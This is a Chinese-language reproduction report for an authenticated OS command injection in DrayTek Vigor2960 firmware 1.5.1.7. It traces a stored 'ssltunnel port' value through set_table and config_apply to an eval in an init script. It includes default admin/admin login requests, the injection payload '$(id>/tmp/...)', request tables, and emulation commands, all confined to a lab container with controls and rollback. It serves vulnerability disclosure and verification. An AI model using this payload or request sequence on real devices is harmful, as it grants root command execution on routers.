# VULN-ssltunnel-port-eval —— DrayTek Vigor2960 1.5.1.7 认证后 `set_table` 写 `ssltunnel_config.ssltunnel.port` 到达 `/etc/init.d/ssltunnel` 的 `eval` 造成命令注入（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`/etc/version` = `Vigor2960 / 1.5.1.7_Beta / 1.0 / 2026-09-01 20:42:20`，来自 `V2960_1517.all`）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=set_table` 处理（handler vaddr 0x26aa0；权限门 0x1e0d4 要求管理员会话，privilege > 3）→ `options[]` 分支 0x15664（不做字符过滤，直接 `uci_set` 0xa2c0 写入原始值）→ 同一请求内跑包钩子 0x17758 → `/bin/config_apply ssltunnel_config` → `/etc/init.d/ssltunnel apply()`（`/etc/apply_mapping` 第 68 行）→ `restart()` → `start()`，第 215 行：
  `eval "$SSD -q -b -p '$PID_F' -x /usr/sbin/$BIN -S -- -P $port -A 127.0.0.1 -F"`
  （`boot()` 第 190 行同样构造）。`$port` 来自 `ssltunnel_config.ssltunnel.port`
- 触发机理：`$port` 位于被 `eval` 重新解析的双引号字符串里，因此存储在配置值中的 `$( )` / 反引号会被 root shell 执行
- 可观察现象（对照 → 触发）：
  - 认证：`action=login`（admin/admin）→ HTTP 200 正文 `admin` + `Set-Cookie: SESSION_ID_VIGOR`
  - 对照（良性端口）：`set_table` modify `ssltunnel_config/ssltunnel/ssltunnel-config` `port=56418` → HTTP 200 `{"status": 0, ...}`，容器内无 marker，UCI 存到 `56418`
  - 触发：同请求 `port=$(id>/tmp/rv_w1_sslt_pwn)56417` → HTTP 200 `{"status": 0, ...}`，容器内 `/fw/tmp/rv_w1_sslt_pwn` 被创建，内容 `uid=0(root) gid=0(root)`（root `id` 输出）；UCI 里存的是字面量 `$(id>/tmp/rv_w1_sslt_pwn)56417`
  - 对照（负向字段）：同一个 payload 放进 `ssltunnel_auth`（eval 行不使用它）→ HTTP 200 `status 0`，UCI 里按字面量存储，但**不**产生 `/fw/tmp/rv_w1_sslt_neg`
  - 存活：触发后 `GET /mobile/index.html` 仍 HTTP 200，9776 字节；容器保持运行
- 证据（本目录）：
  - `evidence/VULN-ssltunnel-port-eval.pcap` —— 88 帧真实 dumpcap 抓包（sha256 `93246633b160fcaef553646510b7de6f653df7debfddc6d9986ba3a528cf0a16`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-ssltunnel-port-eval.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 需要**管理员会话**（出厂默认口令 `admin/admin`，仅本地仿真环境使用）；`set_table` 在会话门 0x1e0d4 处要求 privilege > 3
- 前提：`ssltunnel_config.ssltunnel.status` 为 `enable`（出厂配置即是），否则 `start()` 会在 `eval` 行之前返回
- **容器内测试预置（非漏洞链的一部分）**：`acc_ctrl.access_control.sslproxy_port=44300`（`chroot /fw /sbin/uci set` + `commit`）。原因：`/etc/init.d/acc_ctrl apply()`（176-198 行）会比较 runtime 与 committed 的 `web_port/https_port/sslvpn_port/server_cert/sslproxy_port`，不一致就 `(sleep 5s && /etc/init.d/lighttpd restart) &`；一次性仿真容器里重启 entrypoint 的 lighttpd 子进程会让容器退出。预置后两边相等，该分支不触发。真实设备上该分支只是重启 web 服务，不影响 `ssltunnel start()` 里 `eval` 已经执行的事实
- 副作用与恢复：PoC 每次运行前清掉本轮的 marker 文件（幂等）、重写 `ssltunnel_config` 的预置/触发值，结束时用 uci 把 `ssltunnel_config.ssltunnel.port` 恢复为出厂 `56417`、`ssltunnel_auth` 恢复为 `pap` 并 commit（不触发 config_apply）。本次验证后容器仍在运行，`acc_ctrl` 保留 `sslproxy_port=44300` 预置
- 只跑了 `id` 重定向到 marker 文件，未执行破坏性命令；未做持久化利用（值写入配置后，重启/再次 apply 会重新执行）
- 明确规定不覆盖：真机；`/etc/init.d/ssltunnel` `boot()` 第 190 行路径；其他 `set_table` eval sink（round 7/8/9 的其它 action）

## 3. 复现环境

- 固件：`Vigor2960_v1.5.1.7.zip`（sha256 `996316fa351d41c31ab68de364e5bf88c3f332e5873adf5bf9d5a8fa44cad185`）内 `V2960_1517.all`（sha256 `3367ec205f75bc0e02182f45d87484f0192f8951cb52866861820208d203584c`）；UBIFS rootfs 解包到镜像 `/fw`
- 架构：ARM 32-bit EABI4 LSB（glibc 2.7），容器内 `qemu-arm-static` + `chroot /fw` 跑原厂 lighttpd（mod_cgi 调 `mainfunction.cgi`）；容器内 `python3` 可用；`/fw/etc/config` 是指向 `/etc/persistence/config` 的符号链接
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`（本次验证实例为 127.0.0.1:18121），验证完 `docker rm -f`
- 容器内只有 lighttpd 在跑（`ssltunnel` 守护进程由 `config_apply` 在触发时启动）

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
# 容器内测试预置（PoC 自己也会做）：避免 acc_ctrl apply 重启 lighttpd 导致容器退出
docker exec vigor2960-1517 sh -c \
  'chroot /fw /sbin/uci set acc_ctrl.access_control.sslproxy_port=44300 && \
   chroot /fw /sbin/uci commit acc_ctrl'
bash "$KIT/scripts/repro-verify.sh" "$PROJ/poc/vuln-ssltunnel-port-eval.py" \
     --target http://127.0.0.1:18096 --cve VULN-ssltunnel-port-eval \
     --project "$PROJ" --capture-port 18096 --update-manifest --timeout 180
docker rm -f vigor2960-1517
```

本次生成上述 PCAP 时实际用的宿主端口是 18121（抓包 filter `tcp port 18121`，见 `evidence/MAP.tsv`），容器名 `vigor2960-rv1`；换端口时把 `--target` 与 `--capture-port` 同步改掉即可。

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-ssltunnel-port-eval.py --target http://127.0.0.1:18096 --container vigor2960-1517`（`REPRO_NONCE` 由 `repro-verify.sh` 注入，PoC 把它放进每个请求的 `X-Repro-Nonce` 头）。该 PoC 的每个 `set_table` 请求会跑完整的 `config_apply`（约 12-13 秒/次），整轮约 35-45 秒。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-ssltunnel-port-eval.pcap`，88 帧，23 kB，抓包时长 32.2 秒，sha256 `93246633b160fcaef553646510b7de6f653df7debfddc6d9986ba3a528cf0a16`
- 本次运行 nonce：`RV-c6abe51f31b9f3c4d94d0290`（见 `MANIFEST.json`；PCAP 原始字节里可检索到它，证明抓包来自本次 PoC 运行）
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18121`，started_at=`2026-12-22T04:10:43Z`，stopped_at=`2026-12-22T04:11:18Z`，tag=`rv-VULN-ssltunnel-port-eval-1797912643-2522177`
- 复核：`capinfos evidence/VULN-ssltunnel-port-eval.pcap`；`grep -a 'RV-c6abe51f31b9f3c4d94d0290' evidence/VULN-ssltunnel-port-eval.pcap`
- 逐流摘要（`tshark -r ... -Y 'http.request'`，5 个 POST + 1 个 GET，均有响应）：

| 帧 | 请求（POST `/cgi-bin/mainfunction.cgi`，解码后摘要） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=get_validation_code&rtick=...` | 12 | 200 |
| 20 | `action=login&formusername=YWRtaW4=&formpassword=YWRtaW4=&formcaptcha=bnVsbA==&rtick=...` | 26 | 200，`admin` |
| 34 | `action=set_table&jsondata=[{"action":"modify","config":"ssltunnel_config","table":"ssltunnel","sectiontype":"ssltunnel-config","options":[{"option":"port","value":"56418"}]}]`（对照） | 42 | 200，81 B `{"status": 0,...}` |
| 52 | 同上 `options:[{"option":"port","value":"$(id>/tmp/rv_w1_sslt_pwn)56417"}]`（触发） | 58 | 200，81 B `{"status": 0,...}` |
| 68 | `options:[{"option":"port","value":"56417"},{"option":"ssltunnel_auth","value":"$(id>/tmp/rv_w1_sslt_neg)56417"}]`（负向对照） | 72 | 200，81 B `{"status": 0,...}` |
| 80 | GET `/mobile/index.html`（触发后存活检查） | 84 | 200，9776 B |

### 5.2 关键响应 / 容器内观察

- 对照（`port=56418`）：HTTP 200，81 字节 `{"response": {"status": 0,"startRows": 0,"endRow": 0,"totalRows": 0,"data": []}}`；容器 `/fw/tmp/rv_w1_sslt_pwn` 不存在；`chroot /fw /sbin/uci get ssltunnel_config.ssltunnel.port` = `56418`
- 触发（`port=$(id>/tmp/rv_w1_sslt_pwn)56417`）：HTTP 200，81 字节同款 JSON；`docker exec ... cat /fw/tmp/rv_w1_sslt_pwn` = `uid=0(root) gid=0(root)`（`id` 的输出，非 24 字节以外的东西）；UCI 里存的是字面量 `$(id>/tmp/rv_w1_sslt_pwn)56417`
- 负向对照（payload 放 `ssltunnel_auth`）：HTTP 200 `status 0`；UCI 里按字面量存储 `$(id>/tmp/rv_w1_sslt_neg)56417`；`/fw/tmp/rv_w1_sslt_neg` 不存在 —— 说明命令替换只在被 eval 行使用的字段（`ssltunnel.port`）上触发，`set_table`/`uci_set` 自身不执行
- 触发后 `GET /mobile/index.html` → HTTP 200，9776 字节（容器存活）
- PoC 结束时把 `ssltunnel_config.ssltunnel.port` 恢复为 `56417`、`ssltunnel_auth` 恢复为 `pap` 并 commit（已核验）
- PoC 每次请求都带 `X-Repro-Nonce: RV-c6abe51f31b9f3c4d94d0290`（本次运行由 `repro-verify.sh` 生成），该值可在 PCAP 原始字节中检索到

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 预置 | 容器内 `uci set acc_ctrl.access_control.sslproxy_port=44300` + commit | 生效，值 44300 | 44300 |
| 认证 | `action=login`（admin/admin） | 200 正文 `admin` + `Set-Cookie: SESSION_ID_VIGOR` | 200 `admin` |
| 对照 | `set_table` `ssltunnel.port=56418` | 200 `status 0`，无 marker，UCI=`56418` | 200，81 B，`status 0`；无 marker；UCI=`56418` |
| 触发 | `set_table` `ssltunnel.port=$(id>/tmp/rv_w1_sslt_pwn)56417` | 200 `status 0`，marker 出现且内容为 `id` 输出 | 200，81 B；`/fw/tmp/rv_w1_sslt_pwn` = `uid=0(root) gid=0(root)`；UCI 字面量存储 |
| 负向对照 | 同 payload 放 `ssltunnel_auth` | 200 `status 0`，无 marker | 200，81 B；无 `/fw/tmp/rv_w1_sslt_neg`；字面量存储 |
| 存活 | 触发后 `GET /mobile/index.html` | 200 | 200，9776 B |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，仅 vendor lighttpd + mainfunction.cgi + 容器内 shell 脚本）验证，未上真机；未验证其他固件版本
- 需要管理员会话（PR:H，privilege > 3）；未测低权限账号能否写 `ssltunnel_config` 的该字段
- 容器内预置 `sslproxy_port=44300` 是**测试环境需要**（见 §2），不是漏洞前提；真机上不需要该预置
- 只注入 `id` 重定向到 marker；未做持久化重启验证（`boot()` 第 190 行路径未动态验证）、未做其它命令
- 未测 `ssltunnel_config.ssltunnel.status=disable` 情况（此时 `start()` 提前返回，eval 不执行）
- 恢复出厂值只覆盖 `port` 与 `ssltunnel_auth` 两个被本次 PoC 改过的字段；`acc_ctrl` 保留 `sslproxy_port=44300` 预置
- `evidence/VULN-ssltunnel-port-eval.pcap` 里可见实验环境默认口令 `admin/admin` 的 base64 与会话 Cookie 值（出厂默认、仅本地仿真），以及 payload 串
- hunt 阶段证据（sealed JSON，无 PCAP）在归档目录 `../draytek_vigor2960_1.5.1.7_hunt10/hunt/findings/VULN-ssltunnel-port-eval.md`，与本复现交付互相独立

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` `set_table` handler vaddr 0x26aa0；`options[]` 分支 0x15664 → `uci_set` 0xa2c0；包钩子 0x17758；权限门 0x1e0d4；`/bin/config_apply`；`/etc/apply_mapping` 第 68 行；`/etc/init.d/ssltunnel` 第 139-148、190、200-223 行；`/fw/etc/functions.sh` 第 138-143 行；`/etc/init.d/acc_ctrl` 第 176-198 行。反汇编存档 `../draytek_vigor2960_1.5.1.7_build/work/dis17.txt`
- 相关：同根因不同 sink —— round-7 `VULN-settable-opts-mshow-eval`、round-8 `VULN-settable-opts-sed-eval`、round-9 `VULN-ipsecpolicy-ucishow-eval`；prior art CVE-2026-129452（Vigor2960 1.5.1.6 `set_table` 命令注入，公告称 1.5.1.7 已修）
- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
